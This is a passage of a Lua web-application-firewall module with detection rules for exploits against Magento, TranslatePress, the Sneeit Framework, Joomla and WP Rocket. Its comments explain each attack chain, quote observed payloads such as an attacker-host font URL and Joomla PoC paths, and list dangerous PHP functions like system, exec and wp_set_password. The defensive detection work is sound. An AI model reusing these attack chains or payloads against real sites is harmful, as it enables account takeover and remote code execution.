-- /index.php in front still routes.
do
  local function sessionreaper_route(uri)
    local u = lower(uri or "")
    local _, e = u:find("/customer/address_file/upload", 1, true)
    if not e then return false end
    local nx = u:sub(e + 1, e + 1)
    return nx == "" or nx == "/"
  end
  _M.sessionreaper_route = sessionreaper_route

  -- Rule 329's object marker, plus a `+` in the length (`o:+31:"`):
  -- PHP 8.3.6 rejects the sign, but 7.0 / 7.1's var_unserializer.re takes
  -- `uiv = [+]? [0-9]+`, and EOL 2.3 shops run old PHP.
  -- Same match as `_has_php_object_marker(s) or s:find("[oc]:%+%d+:\"")`,
  -- but each marker is found with a plain find and checked by an anchored
  -- match there: five unanchored pattern scans cost ~1 ms per 30 KB part
  -- (an image upload on the route), the plain finds a few microseconds.
  local SR_MARKERS = {
    { "o:", "^o:%+?%d+:\"" }, { "c:", "^c:%+?%d+:\"" },
    { "o%3a", "^o%%3a%d+%%3a%%22" }, { "c%3a", "^c%%3a%d+%%3a%%22" },
  }
  local function sessionreaper_object(s)
    for i = 1, #SR_MARKERS do
      local lit, pat = SR_MARKERS[i][1], SR_MARKERS[i][2]
      local p = s:find(lit, 1, true)
      while p do
        if s:find(pat, p) then return true end
        p = s:find(lit, p + 1, true)
      end
    end
    return false
  end

  local function sessionreaper_stored_name(fname)
    local b = (fname or ""):match("^.*[/\\](.*)$") or fname or ""
    return (lower(b):gsub("[^a-z0-9_%.%-]+", "_"))
  end

  function _M.detect_cve_magento_sessionreaper(uri, method, body, headers, body_unread)
    if body_unread or method ~= "post" or not body then return nil end
    local ct_raw = php_content_type(headers)
    if php_media_type(ct_raw) ~= "multipart/form-data" then return nil end
    local on_route = sessionreaper_route(uri)
    -- a body the edge could not read at all (HTTP/3 with no length, a read
    -- that failed open) is still one the edge did not hold whole
    if body == "" then
      return (on_route and body_was_cut(body, headers)) and "OVERSIZE" or nil
    end
    local objected = false
    for _, f in ipairs(php_file_parts(body, ct_raw)) do
      local is_sess = sessionreaper_stored_name(f[1]):sub(1, 5) == "sess_"
      if on_route and is_sess then return "SESSION_FILE" end
      -- the object scan only where it can decide: every part on the route
      -- (until one holds an object), a `sess_` part elsewhere
      if (on_route and not objected) or is_sess then
        if sessionreaper_object(lower(body:sub(f[2], f[3]))) then
          if not on_route then return "OTHER_ROUTE" end
          objected = true
        end
      end
    end
    if not on_route then return nil end
    -- OVERSIZE (block) before SESSION_OBJECT (logonly): a decoy object in
    -- an early part must not hide a sess_ part past the 32 KB cut.
    if body_was_cut(body, headers) then return "OVERSIZE" end
    if objected then return "SESSION_OBJECT" end
    return nil
  end
end

-- Rules 10018 / 10019 — CVE-2026-19632, TranslatePress (translatepress-
-- multilingual) <= 3.3.1 unauthenticated account takeover (CVSS 9.8, fixed in
-- 3.3.2). Source: the 3.3.1 -> 3.3.2 diff from downloads.wordpress.org, read
-- 2026-10-08, and the titan capture (villadimitramykonos.com, 2026-10-08).
-- Every 2.x/3.x release on the fleet carries the same code path.
--
-- The chain: (1) the attacker requests a password reset for the admin. With
-- `trp-edit-translation=preview` on the request, force_language_in_preview()
-- switches the request to the first non-default language, so wp_mail_filter()
-- runs the reset mail through translate_page() and automatic string saving
-- stores its lines — the reset URL with its key included — as original
-- strings. (2) wp_ajax_nopriv_trp_get_translations_regular answers
-- unauthenticated callers and looks dictionary rows up by the client's
-- `string_ids`, so the attacker walks the ids and reads the key back. 3.3.2
-- skips mail translation on wp-login.php and admin requests and makes the
-- action editor-only.
--
-- 10018 / 10020 RESET_PREVIEW: `trp-edit-translation` on a password-reset
-- POST — wp-login.php's lostpassword/retrievepassword action, or
-- WooCommerce's lost-password POST (wc_reset_password /
-- woocommerce-lost-password-nonce; it mails through the same filter). WordPress
-- reads `action` from $_REQUEST. Fleet-wide the only sighting in the retained
-- edge logs (2026-09-15 .. 10-08) is the titan attack, but the parameter has
-- one legitimate source: the preview script (trp-iframe-preview-script.js) adds
-- it as a hidden input to every form in the translation editor's preview. A
-- translator is logged in, so a request with a WordPress login cookie is filed
-- under 10020 (edge 403, autoblock held in code); without one it is 10018,
-- armed. Fields are read as PHP reads them (php_request_fields) and any value
-- of a repeated field counts. Residuals: a theme/plugin AJAX reset handler
-- reached with `trp-edit-translation=preview` in the Referer or
-- `_wp_http_referer` (the plugin copies it into $_REQUEST for front-end AJAX),
-- and a field in a part of the body the WAF did not see (past
-- waf_body_max_len, or a chunked POST outside cfm.lua's body allowlist, which
-- it does not read) — the same limit every body rule has. A "body not seen"
-- tag was tried and dropped: on the armed 10018 it would ban a translator
-- whose large form was submitted in the preview after their login expired.
--
-- 10019 ID_LOOKUP: action=trp_get_translations_regular with a non-empty
-- `string_ids` from a client without a WordPress login cookie. Only
-- trp-editor.js sends string_ids, and only logged-in translators load it; the
-- logged-out front end (trp-translate-dom-changes.js) never does. The cookie
-- gate is an FP filter, not a control: a junk wordpress_logged_in_ cookie
-- bypasses it (WordPress then treats the caller as logged out and the leak
-- works). 10018 stops the storing step for the default-locale admin; an admin
-- whose own locale is a secondary language has the reset mail stored without
-- the preview trick, and only the update closes that case.
local TRP_RESET_ACTIONS = { lostpassword = true, retrievepassword = true }

-- Any value of field `name` that satisfies pred, CRs dropped (rfc1867 strips
-- one before a boundary, and another wherever a 5120-byte read window ends on
-- a partial boundary match; dropping them all over-reads, never under-reads).
local function any_value(f, name, pred)
  local t = f[name]
  if not t then return false end
  for _, v in ipairs(t) do
    if pred((v:gsub("\r", ""))) then return true end
  end
  return false
end

-- Returns the tag and whether the request carries a WordPress login cookie:
-- the caller files a logged-in hit under rule 10020 (edge 403, ban held) —
-- TranslatePress's preview script adds `trp-edit-translation=preview` to EVERY
-- form in the editor preview, so a translator submitting a lost-password form
-- there sends this exact request. The attack needs no login; a junk cookie
-- only trades the ban for the 403.
function _M.detect_cve_translatepress_reset_preview(method, args, body, headers, cookie, _nab, get_fields)
  -- Both reset forms send the mail only on POST (wp-login.php calls
  -- retrieve_password() under $http_post); a GET of the form cannot store it.
  if method ~= "post" then return nil end
  if not field_gate_open(method, args, body, headers, _nab, "trp-edit-translation") then return nil end
  local f = request_fields(method, args, body, headers, get_fields)
  if not f["trp-edit-translation"] then return nil end
  local tag
  if any_value(f, "action", function(v) return TRP_RESET_ACTIONS[v] end) then
    tag = "LOSTPASSWORD"
  elseif f.user_login and (f.wc_reset_password or f["woocommerce-lost-password-nonce"]) then
    tag = "WC_LOSTPASSWORD"
  end
  if not tag then return nil end
  return tag, has(lower(cookie or ""), "wordpress_logged_in_")
end

function _M.detect_cve_translatepress_id_lookup(method, args, body, headers, cookie, _nab, get_fields)
  if has(lower(cookie or ""), "wordpress_logged_in_") then return nil end
  if not field_gate_open(method, args, body, headers, _nab, "trp_get_translations_regular", true) then
    return nil
  end
  local f = request_fields(method, args, body, headers, get_fields)
  if not any_value(f, "action", function(v) return v == "trp_get_translations_regular" end) then
    return nil
  end
  -- Anything but an empty list (`[]`): the ids are cast server-side, so a
  -- `[true]` reads row 1 as well as a `[1]` does.
  if any_value(f, "string_ids", function(v) return v:find("[^%s%[%]]") ~= nil end) then return "STRING_IDS" end
  return nil
end

-- Rule 10036 — CVE-2025-6389 (and the same shape on the mega menu), Sneeit Framework (bundled with ThemeForest
-- themes, e.g. Flat News) <= 8.3: unauthenticated RCE. Source: the CVE record
-- (NVD) — sneeit_articles_pagination_callback() "accept[s] user input and
-- then pass[es] that through call_user_func()" — plus the requests captured
-- on our fleet (mars, 2026-11/12), which carry the callable in `callback` and
-- its argument in `args`, on admin-ajax.php with action
-- sneeit_articles_pagination or sneeit_compact_menu_mega_content (the second
-- is the same request shape on the mega-menu handler, seen in the wild; the
-- CVE record names only the pagination callback, so a MEGA_MENU hit carries
-- no CVE id in its reason).
--
-- Keyed on the fields, not the path (a security plugin can rename
-- admin-ajax.php): one of those actions AND a `callback` naming a function an
-- attacker wants (SNEEIT_DANGEROUS: code/command execution, file writes,
-- user and option writes, callback runners). The theme's own pagination and
-- mega menu pass the theme's renderer, never one of these. PHP resolves a
-- function name case-insensitively and ignores one leading `\` (the global
-- namespace), so both are folded; a `Class::method` string or an array
-- callable is not matched (no observed exploit uses one). Residuals: a
-- function outside the list, and a callback past a body cut at
-- waf_body_max_len (as for every field-keyed rule). wp_ajax(_nopriv)_
-- handlers run for any method, and the handler reads $_REQUEST, so the query
-- string and a urlencoded or multipart body are read (php_request_fields).
-- In a do block: this chunk is at LuaJIT's 200-local limit.
do
local SNEEIT_ACTIONS = {
  sneeit_articles_pagination = true,
  sneeit_compact_menu_mega_content = true,
}
local SNEEIT_DANGEROUS = {}
for name in ([[
  system exec shell_exec passthru popen proc_open pcntl_exec assert
  create_function call_user_func call_user_func_array forward_static_call
  forward_static_call_array array_map array_filter array_walk
  array_walk_recursive array_reduce usort uasort uksort iterator_apply
  preg_replace preg_replace_callback register_shutdown_function
  register_tick_function set_error_handler set_exception_handler
  spl_autoload_register ob_start
  file_put_contents file_get_contents fopen fwrite fputs readfile
  show_source highlight_file copy rename unlink rmdir mkdir chmod chown
  symlink link touch tempnam move_uploaded_file glob scandir opendir
  parse_str extract putenv getenv ini_set ini_alter dl phpinfo
  unserialize maybe_unserialize
  mail wp_mail fsockopen pfsockopen stream_socket_client curl_exec
  wp_insert_user wp_create_user wp_update_user wp_set_password
  wp_set_current_user wp_set_auth_cookie wp_delete_user
  add_option update_option delete_option
  add_site_option update_site_option delete_site_option
  add_user_meta update_user_meta get_users get_userdata get_user_by
  activate_plugin activate_plugins deactivate_plugins delete_plugins
  switch_theme download_url unzip_file media_sideload_image
  media_handle_sideload wp_delete_file wp_delete_attachment
  wp_create_nonce
  map_deep array_diff_ukey
  array_udiff preg_replace_callback_array mb_ereg_replace_callback
  header_register_callback session_set_save_handler error_log
  insert_with_markers load_template get_defined_constants get_defined_vars
  wp_load_alloptions parse_ini_file wp_remote_get wp_remote_post
  update_user_option update_metadata add_metadata grant_super_admin
  add_existing_user_to_blog update_network_option add_network_option
  wp_insert_post wp_update_post wp_schedule_single_event wp_schedule_event
]]):gmatch("%S+") do SNEEIT_DANGEROUS[name] = true end
-- Generic hook / render / dump functions a theme could plausibly pass as its
-- own renderer: reported under a `_HOOK` tag the check site holds at logonly
-- whatever the rule's mode, until a fleet read shows real traffic never
-- sends them.
local SNEEIT_GENERIC = {}
for name in ([[
  do_shortcode apply_filters do_action apply_filters_ref_array
  do_action_ref_array get_option print_r var_dump var_export file
]]):gmatch("%S+") do SNEEIT_GENERIC[name] = true end

function _M.detect_cve_sneeit_callback(method, args, body, headers, _nab, get_fields)
  if not field_gate_open(method, args, body, headers, _nab, "sneeit_", true) then return nil end
  local f = request_fields(method, args, body, headers, get_fields)
  if not f.callback then return nil end
  local tag
  if any_value(f, "action", function(v) return v == "sneeit_articles_pagination" end) then
    tag = "PAGINATION"
  elseif any_value(f, "action", function(v) return SNEEIT_ACTIONS[v] ~= nil end) then
    tag = "MEGA_MENU"
  else
    return nil
  end
  -- PHP resolves a function name case-insensitively and drops one leading `\`.
  -- The third return is the callable as PHP resolves it, for the evidence line.
  local function fn(v) return (lower(v):gsub("^\\", "")) end
  local name
  if any_value(f, "callback", function(v)
    if SNEEIT_DANGEROUS[fn(v)] == true then name = fn(v) return true end
  end) then
    return tag, false, name
  end
  if any_value(f, "callback", function(v)
    if SNEEIT_GENERIC[fn(v)] == true then name = fn(v) return true end
  end) then
    return tag .. "_HOOK", true, name
  end
  return nil
end
end

-- Rule 10037 — CVE-2023-23752, Joomla! 4.0.0–4.2.7: improper access check
-- in the webservice (API) endpoints (KEV). Sources: the Joomla advisory
-- (20230201, via the CVE record), the 4.2.7 -> 4.2.8 diff of
-- libraries/src/Router/ApiRouter.php (the fix only drops a `public` key from
-- the query before it is merged into the route vars), 4.2.7's
-- ApiApplication.php (`$route['vars']['public'] === false` is the whole
-- check, so ANY query value — `0`, empty, an array — passes it), the public
-- PoCs (Metasploit joomla_api_improper_access_checks, Vulhub:
-- /api/index.php/v1/config/application?public=true and /v1/users), and the
-- fleet (earth, 2026-12: 32 of exactly that GET, which Imunify blocked).
--
-- Keyed on a `public` query key as PHP's parse_str registers it (Joomla's
-- Uri::getQuery(true)), read through php_request_fields, on a request to the
-- API front controller: `/api/index.php/` anywhere in the path (`INDEX`; a
-- subdirectory install reaches it the same way). Joomla's .htaccess also
-- rewrites a root `/api/...` path to it; that form is `SEF`, limited to the
-- two routes that leak (`/api/v1/config/`, `/api/v1/users`), and the check
-- site holds it at logonly whatever the mode: other apps serve /api/v1/users
-- too. A legitimate Joomla API client never sends `public` (4.2.8: "only
-- supported coming from the route definition").
do
local JOOMLA_PUBLIC_WANT = { public = true }
function _M.detect_cve_joomla_api_public(uri, args, headers)
  if not args or args == "" then return nil end
  local lu = lower(uri or "")
  local tag
  if lu:find("/api/index.php/", 1, true) then
    tag = "INDEX"
  elseif lu:find("^/api/v1/config/") or lu:find("^/api/v1/users/?$") or lu:find("^/api/v1/users/") then
    tag = "SEF"
  else
    return nil
  end
  -- joomla/uri 2.0.4 (4.2.7's lock) turns a literal `&amp;` into `&` before
  -- parse_str (AbstractUri::parse, case-sensitive), so `?x=1&amp;public=1`
  -- registers `public` for Joomla while plain PHP reads `amp;public`.
  if args:find("&amp;", 1, true) then args = args:gsub("&amp;", "&") end
  local f = _M.php_request_fields("get", args, "", headers, JOOMLA_PUBLIC_WANT)
  if not f.public then return nil end
  return tag
end
end

-- ── WP Rocket beacon (rules 10034 / 10035) ────────────────────────────────
-- CVE-2026-125812 (WP Rocket < 3.24.2). The page beacon (assets/js/wpr-beacon.js)
-- POSTs to admin-ajax.php, nopriv: action=rocket_beacon, rocket_beacon_nonce
-- (printed into every page, so no protection), url, is_mobile, status, and
-- results, a JSON object {lcp, lrc, preload_fonts, preconnect_external_domain}.
-- PreconnectExternalDomains\AJAX\Controller::add_data() stored each
-- preconnect_external_domain entry through sanitize_url() only, so a full URL
-- went in; the page then printed it as <link rel="dns-prefetch" href=…>, where
-- LazyLoad for CSS background images and Host Fonts Locally picked it up,
-- fetched it and wrote it to the cache under a name taken from its path
-- (wp-content/cache/background-css/…/x.php). The 3.24.2 fix
-- (OriginTrait::get_origin) keeps only
-- scheme://host[:port]. The browser sends `url.origin` and nothing else
-- (wpr-beacon.js BeaconPreconnectExternalDomain.processElement), so anything
-- else in that list is the exploit, whether or not the site is exposed.
do
  -- An origin as URL.origin serializes it: "null" (an opaque origin), or
  -- scheme://host[:port], the host a DNS name, an IPv4 address or a bracketed
  -- IPv6 one, the port digits. A trailing "/" is tolerated (the fix does
  -- too). Any scheme: an extension's element is chrome-extension://<id>.
  -- The host part is taken as wide as a browser serializes it (an unrendered
  -- `https://{{cdn}}/x.js` gives origin `https://{{cdn}}`, a comma-joined
  -- href `https://a.com,https`, and a broken `<link href="https://x.grlink
  -- href=https…">` gives `https://x.grlink href=https`, a SPACE in the host:
  -- real visitors of dryator.gr, 2026-12-01/02): a refused origin 403s
  -- every visitor's beacon on that page. What the exploit needs is a path,
  -- query or fragment, so the authority may hold anything but `/ ? # @ \`
  -- and control characters (a space is not one), a `%` only as one of the
  -- escapes below, and a `:` only as a port or inside a bracketed IPv6
  -- address. (Chromium 158 serializes that dryator.gr href with `%20`, not a
  -- space: the raw space is accepted too, for any browser that keeps it.)
  -- A host-only value cannot name a cache file (generate_path takes the
  -- name from the path).
  -- A host escape Chromium writes for a character it will not put in a host
  -- raw (`%20` for the space of a broken `<link href="https://x.grlink%20
  -- href=…">`: origin `https://x.grlink%20href=https`, dryator.gr): a `%XX`
  -- is accepted when it decodes to a printable character other than
  -- `/ ? # @ \ % : .`, so no escape can stand for a path, a query, a
  -- traversal dot or another escape. Any other `%` refuses the entry.
  local ROCKET_HOST_ESC_DENY = "/?#@\\%:."
  local function rocket_host_esc(h)
    local c = tonumber(h, 16)
    if c >= 0x20 and c < 0x7f and not ROCKET_HOST_ESC_DENY:find(string.char(c), 1, true) then
      return "_"
    end
    return nil  -- keep the `%`, which refuses the entry below
  end
  local function rocket_is_origin(v)
    if v == "" or v == "null" then return true end
    local auth = v:match("^[%a][%w+.-]*://([^/?#@\\%c]*)/?$")
    if not auth or auth == "" then return false end
    auth = auth:gsub("%%(%x%x)", rocket_host_esc)
    if auth:find("%", 1, true) then return false end
    auth = auth:gsub(":%d+$", "", 1)
    if auth:find("^%[[%x:.]+%]$") then return true end
    return auth:find("[:%[%]]") == nil
  end

  -- A JSON reader for the beacon's `results`, as PHP's json_decode reads it
  -- (RFC 8259; at most 511 nested containers, which PHP's default depth 512
  -- allows (measured on PHP 8.3.6; 512 is "Maximum stack depth exceeded"); whitespace is
  -- space, tab, CR, LF only). Objects are kept as an ordered list of
  -- {key, value} so a duplicate key is seen too (PHP keeps the last; every
  -- one is checked, the safe side). A literal is {lit = …} and a number
  -- {num = …}, so a string value is always a Lua string. Returns the value,
  -- or nil for text PHP would not decode (and for some it would: invalid
  -- UTF-8 and lone surrogates are not checked here, which only over-reads).
  local ROCKET_JSON_DEPTH = 511
  local function rocket_json(s)
    local pos, n = 1, #s
    local byte, sub, char = string.byte, string.sub, string.char
    local function ws()
      while pos <= n do
        local c = byte(s, pos)
        if c == 32 or c == 9 or c == 10 or c == 13 then pos = pos + 1 else return end
      end
    end
    local function utf8(cp)
      if cp < 0x80 then return char(cp) end
      if cp < 0x800 then return char(0xC0 + math.floor(cp / 0x40), 0x80 + cp % 0x40) end
      if cp < 0x10000 then
        return char(0xE0 + math.floor(cp / 0x1000), 0x80 + math.floor(cp / 0x40) % 0x40, 0x80 + cp % 0x40)
      end
      return char(0xF0 + math.floor(cp / 0x40000), 0x80 + math.floor(cp / 0x1000) % 0x40,
                  0x80 + math.floor(cp / 0x40) % 0x40, 0x80 + cp % 0x40)
    end
    local ESC = { [34] = '"', [92] = "\\", [47] = "/", [98] = "\b", [102] = "\f",
                  [110] = "\n", [114] = "\r", [116] = "\t" }
    local function str()
      pos = pos + 1  -- the opening quote
      local out, start = {}, pos
      while true do
        if pos > n then return nil end
        local c = byte(s, pos)
        if c == 34 then
          out[#out + 1] = sub(s, start, pos - 1)
          pos = pos + 1
          return table.concat(out)
        elseif c == 92 then
          out[#out + 1] = sub(s, start, pos - 1)
          local e = byte(s, pos + 1)
          if e == 117 then
            local h = sub(s, pos + 2, pos + 5)
            if not h:find("^%x%x%x%x$") then return nil end
            local cp = tonumber(h, 16)
            pos = pos + 6
            if cp >= 0xD800 and cp <= 0xDBFF and sub(s, pos, pos + 1) == "\\u" then
              local h2 = sub(s, pos + 2, pos + 5)
              local lo = h2:find("^%x%x%x%x$") and tonumber(h2, 16)
              if lo and lo >= 0xDC00 and lo <= 0xDFFF then
                cp = 0x10000 + (cp - 0xD800) * 0x400 + (lo - 0xDC00)
                pos = pos + 6
              end
            end
            out[#out + 1] = utf8(cp)
          elseif e and ESC[e] then
            out[#out + 1] = ESC[e]
            pos = pos + 2
          else
            return nil
          end
          start = pos
        elseif c < 32 then
          return nil
        else
          pos = pos + 1
        end
      end
    end
    local value
    local function container(open, depth)
      if depth > ROCKET_JSON_DEPTH then return nil end
      pos = pos + 1
      local t = { obj = open == 123 }
      ws()
      local close = open == 123 and 125 or 93
      if byte(s, pos) == close then pos = pos + 1; return t end
      while true do
        ws()
        local k
        if t.obj then
          if byte(s, pos) ~= 34 then return nil end
          k = str()
          if k == nil then return nil end
          ws()
          if byte(s, pos) ~= 58 then return nil end
          pos = pos + 1
          ws()
        end
        local ok, v = value(depth)
        if not ok then return nil end
        t[#t + 1] = t.obj and { k, v } or v
        ws()
        local c = byte(s, pos)
        if c == 44 then pos = pos + 1
        elseif c == close then pos = pos + 1; return t
        else return nil end
      end
    end
    value = function(depth)
      local c = byte(s, pos)
      if c == 34 then
        local v = str()
        return v ~= nil, v
      elseif c == 123 or c == 91 then
        local v = container(c, depth + 1)
        return v ~= nil, v
      end
      for _, lit in ipairs({ "true", "false", "null" }) do
        if sub(s, pos, pos + #lit - 1) == lit then pos = pos + #lit; return true, { lit = lit } end
      end
      local p = pos
      if byte(s, p) == 45 then p = p + 1 end
      local int = s:match("^%d+", p)
      if not int or (#int > 1 and int:sub(1, 1) == "0") then return false end
      p = p + #int
      if byte(s, p) == 46 then
        local frac = s:match("^%d+", p + 1)
        if not frac then return false end
        p = p + 1 + #frac
      end
      local ex = s:match("^[eE][%+%-]?%d+", p)
      if ex then p = p + #ex elseif s:find("^[eE]", p) then return false end
      local num = sub(s, pos, p - 1)
      pos = p
      return true, { num = num }
    end
    ws()
    if pos > n then return nil end
    local ok, v = value(0)
    if not ok then return nil end
    ws()
    if pos <= n then return nil end
    return v
  end
  _M._rocket_json = rocket_json  -- tests

  -- s without `%0a` / `%0d`, nor the ones that form when one goes: what
  -- esc_url's _deep_replace leaves. No two of them can overlap, so the order
  -- of removal does not matter and one pass with a stack gives the same text.
  local function drop_crlf_escapes(s)
    local n
    s, n = s:gsub("%%0[aAdD]", "")
    if n == 0 or not s:find("%%0[aAdD]") then return s end
    local out, top = {}, 0
    for i = 1, #s do
      local c = s:byte(i)
      if (c == 97 or c == 65 or c == 100 or c == 68)
         and top > 1 and out[top] == 48 and out[top - 1] == 37 then
        top = top - 2
      else
        top = top + 1
        out[top] = c
      end
    end
    local t = {}
    for i = 1, top, 4096 do
      t[#t + 1] = string.char(unpack(out, i, math.min(i + 4095, top)))
    end
    return table.concat(t)
  end
  _M._drop_crlf_escapes = drop_crlf_escapes  -- tests

  -- preload_fonts (rule 10034 PRELOAD_FONTS): PreloadFonts\AJAX\Controller
  -- stores each entry through sanitize_url() only (unchanged in 3.24.2) and
  -- the page prints it as a <link rel="preload" as="font"> head item, which
  -- Host Fonts Locally (rewrite_fonts_in_head, over every head item) took for
  -- a Google Fonts stylesheet whenever it held `//fonts.googleapis.com/css`
  -- ANYWHERE (3.24.1's unanchored is_google_font_url) and fetched it from the
  -- attacker's host. Seen in the wild with the preconnect payload
  -- (`https://<ip>.nip.io//fonts.googleapis.com/css2/u.woff2`, mars,
  -- 2026-11-28). The browser reports font FILES (fonts.gstatic.com, the
  -- site's own, or a bucket: storage.googleapis.com and
  -- firebasestorage.googleapis.com are legitimate), never the Google Fonts
  -- CSS host, so an entry naming fonts.googleapis.com is refused (wider than
  -- 3.24.1's `//fonts\.googleapis\.com\/css`, flags Umsi). It is matched as
  -- PHP will store it (reviews 5, 6): wp_unslash (stripslashes) drops the
  -- backslashes and turns `\0` into a NUL,
  -- esc_url turns a space into %20, deletes every character outside its
  -- set (`<>"{}^`, backtick, tab, NUL, …) and deep-removes %0a / %0d, so
  -- `fonts.googleapis.c<om` is stored as `fonts.googleapis.com`.
  local function rocket_as_stored(v)
    -- stripslashes: `\0` becomes a NUL (which esc_url then deletes), `\x`
    -- becomes `x`; any backslash left is dropped too (over-reads only)
    local s = v:gsub("\\(.?)", function(c) if c == "0" then return "" end return c end):gsub("\\", "")
    s = s:gsub(" ", "%%20")
    s = s:gsub("[^%w%-~+_%.%?#=!&;,/:%%@%$|%*'%(%)%[%]\128-\255]", "")
    return lower(drop_crlf_escapes(s))
  end
  local function rocket_bad_font(v)
    return rocket_as_stored(v):find("fonts.googleapis.com", 1, true) ~= nil
  end

  -- The first bad entry of one `results` text and its tag (NON_ORIGIN for
  -- preconnect_external_domain, PRELOAD_FONTS for preload_fonts), false when
  -- there is none, nil when the text is not JSON PHP would decode into an
  -- object. add_data() iterates `(array) $results-><key>`: a string is one
  -- entry, an array or an object its values; a non-string entry is no URL (a
  -- number casts to digits, an array is a TypeError).
  local ROCKET_LISTS = {
    preconnect_external_domain = { tag = "NON_ORIGIN",
                                   bad = function(v) return not rocket_is_origin(v) end },
    preload_fonts              = { tag = "PRELOAD_FONTS", bad = rocket_bad_font },
  }
  local function rocket_bad_preconnect(text)
    local doc = rocket_json(text)
    if type(doc) ~= "table" then return nil end
    if not doc.obj then return false end  -- `$results->…` on a non-object is null
    for _, kv in ipairs(doc) do
      local list = ROCKET_LISTS[kv[1]]
      if list then
        local function bad(v) return type(v) == "string" and list.bad(v) end
        local v = kv[2]
        if type(v) == "string" then
          if bad(v) then return v, list.tag end
        elseif type(v) == "table" and v.lit == nil and v.num == nil then
          for _, e in ipairs(v) do
            local ev = v.obj and e[2] or e
            if bad(ev) then return ev, list.tag end
          end
        end
      end
    end
    return false
  end

  -- A beacon body the edge did not hold whole. The browser's FormData has
  -- six fields, results LAST, and results is not bounded (its LCP list is
  -- every visible candidate with srcset / sources, data: URIs included), so a
  -- legitimate beacon over waf_body_max_len is cut inside results: that shape
  -- is logged (10035 OVERSIZE_RESULTS), never refused. A cut body that is not
  -- that shape is 10034 OVERSIZE (a 403): no results, or one that does not
  -- run to the end of the held body, a second results (PHP keeps the last),
  -- a field the beacon never sends (padding), a short field over
  -- ROCKET_SHORT_MAX, or no body at all (the action came from the query,
  -- where the beacon never puts it).
  local ROCKET_FIELDS = { action = true, rocket_beacon_nonce = true, url = true,
                          is_mobile = true, status = true, results = true }
  local ROCKET_SHORT_MAX = 4096
  -- The one results value must run to the END of the held body: only then
  -- is the cut inside it. The reader does not report every part (a file
  -- part, a part with an empty name or no Content-Disposition, a part whose
  -- header block the cut ends), so padding hidden in one of those would
  -- otherwise read as "only beacon fields"; with results past the cut, it
  -- is not reported at all (review 3, checked against PHP 8.3.6's rfc1867).
  local function results_runs_to_end(body, headers, v)
    if php_media_type(php_content_type(headers)) == "multipart/form-data" then
      if v == "" then return body:find("\r?\n\r?\n$") ~= nil end
      if body:sub(-#v) == v then return true end
      -- the cut (or a body of exactly the cap) landed inside the closing
      -- delimiter, right after results (review 4: a beacon of 32768 to
      -- ~32812 bytes was refused)
      local bnd = php_mp_boundary(php_content_type(headers)) or ""
      for _, close in ipairs({ "\r\n--" .. bnd .. "--\r\n", "\n--" .. bnd .. "--\n" }) do
        for k = 1, #close do
          local t = close:sub(1, k)
          if #body > #t and body:sub(-#t) == t and body:sub(-#t - #v, -#t - 1) == v then return true end
        end
      end
      return false
    end
    -- urlencoded: the last raw pair is results=… (its key decoded)
    local last = body:match("^.*&(.*)$") or body
    local key = last:match("^([^=]*)=") or ""
    if key:find("[%%+]") then key = _form_unescape(key) end
    if key:find("[%z %.%[]") then key = php_var_name(key) end
    return key == "results"
  end
  local function rocket_cut_tag(method, body, headers)
    if body == "" then return "OVERSIZE", "exploit" end
    local all = _M.php_request_fields(method, "", body, headers)
    local res = all.results
    if not res or #res ~= 1 then return "OVERSIZE", "exploit" end
    for name, t in pairs(all) do
      if not ROCKET_FIELDS[name] then return "OVERSIZE", "exploit" end
      if name ~= "results" then
        for _, v in ipairs(t) do
          if #v > ROCKET_SHORT_MAX then return "OVERSIZE", "exploit" end
        end
      end
    end
    -- JSON.stringify of an object: `{"` first. A results "value" that is the
    -- tail of a header line rfc1867 cut at 5120 bytes (padding in the
    -- results part's own headers) is not.
    if not res[1]:find('^{"') then return "OVERSIZE", "exploit" end
    if not results_runs_to_end(body, headers, res[1]) then return "OVERSIZE", "exploit" end
    return "OVERSIZE_RESULTS", "unseen"
  end

  -- Rule 10034: a rocket_beacon POST whose results carry a non-origin
  -- preconnect entry. Tag NON_ORIGIN. add_data() reads $_POST['results'], so
  -- the body; the query is read too (a harmless over-match). The action is
  -- $_REQUEST's, any source. Keyed on the fields, not the path: the beacon
  -- posts to admin_url('admin-ajax.php'), which a security plugin can rename
  -- (Hide My WP's /ajax), and no other endpoint gets action=rocket_beacon
  -- with a results list.
  -- A body the edge did not hold whole (cut past waf_body_max_len, or
  -- declared and not read): rocket_cut_tag above (10034 OVERSIZE, or 10035
  -- OVERSIZE_RESULTS). Residuals: padding sent BEFORE action hides the
  -- action itself (nothing to key on), and padding inside results is the
  -- legitimate large beacon's shape (logged, not refused).
  -- Rule 10035 (logonly) also takes UNPARSED, a results value naming
  -- preconnect (or carrying \u escapes) that the reader above does not
  -- decode, where PHP's json_decode might. Returns tag, rule
  -- ("exploit" / "unseen") and, for NON_ORIGIN / PRELOAD_FONTS / UNPARSED,
  -- the entry (for UNPARSED, the results text from where it names preconnect /
  -- preload) it read, which cfm_waf.lua logs as evidence:
  -- a legitimate beacon refused here (a theme printing a broken font link,
  -- dryator.gr 2026-12-01) is told from the exploit only by that value.
  -- body_deferred: cfm.lua's first pass over a burn-in body (the second pass
  -- reads it); body_unread: a gate that reads no body (the panel ports).
  function _M.detect_cve_wp_rocket_beacon(method, args, body, headers, _nab, get_fields, body_deferred, body_unread)
    if method ~= "post" then return nil end
    if body_deferred or body_unread then return nil end
    if not field_gate_open(method, args, body, headers, _nab, "rocket_beacon", true) then
      return nil
    end
    local f = request_fields(method, args, body, headers, get_fields)
    if not any_value(f, "action", function(v) return v == "rocket_beacon" end) then
      return nil
    end
    local unparsed = false
    local t = f.results
    for _, v in ipairs(t or {}) do
      v = v:gsub("\r", "")
      local r, rtag = rocket_bad_preconnect(v)
      if r then return rtag, "exploit", r end
      if r == nil and not unparsed then
        -- evidence: from the part that made it suspect, not the {"lcp"… head
        local lv = lower(v)
        local p = lv:find("preconnect", 1, true) or lv:find("preload", 1, true) or v:find("\\u", 1, true)
        if p then unparsed = v:sub(p > 20 and p - 20 or 1) end
      end
    end
    if body_was_cut(body or "", headers) then return rocket_cut_tag(method, body or "", headers) end
    if unparsed then return "UNPARSED", "unseen", unparsed end
    return nil
  end
end

do -- own scope: the main chunk is at LuaJIT's 200-local limit
-- Rule 10043: vBulletin 5.x / 6.x before 6.2.2, CVE-2026-61511. The
-- ajax/render/<template> route hands every request field to the template, and
-- some 60 stock templates pass one to runMaths(), which deletes every byte
-- but `+-*=/()0-9^<>&|.` and eval()s the rest. PHP built from digits, `.`
-- (joins them) and `^` (turns them into letters) then runs without a login.
-- Read from vBulletin 5.7.0's runMaths(), its compiled templates and its
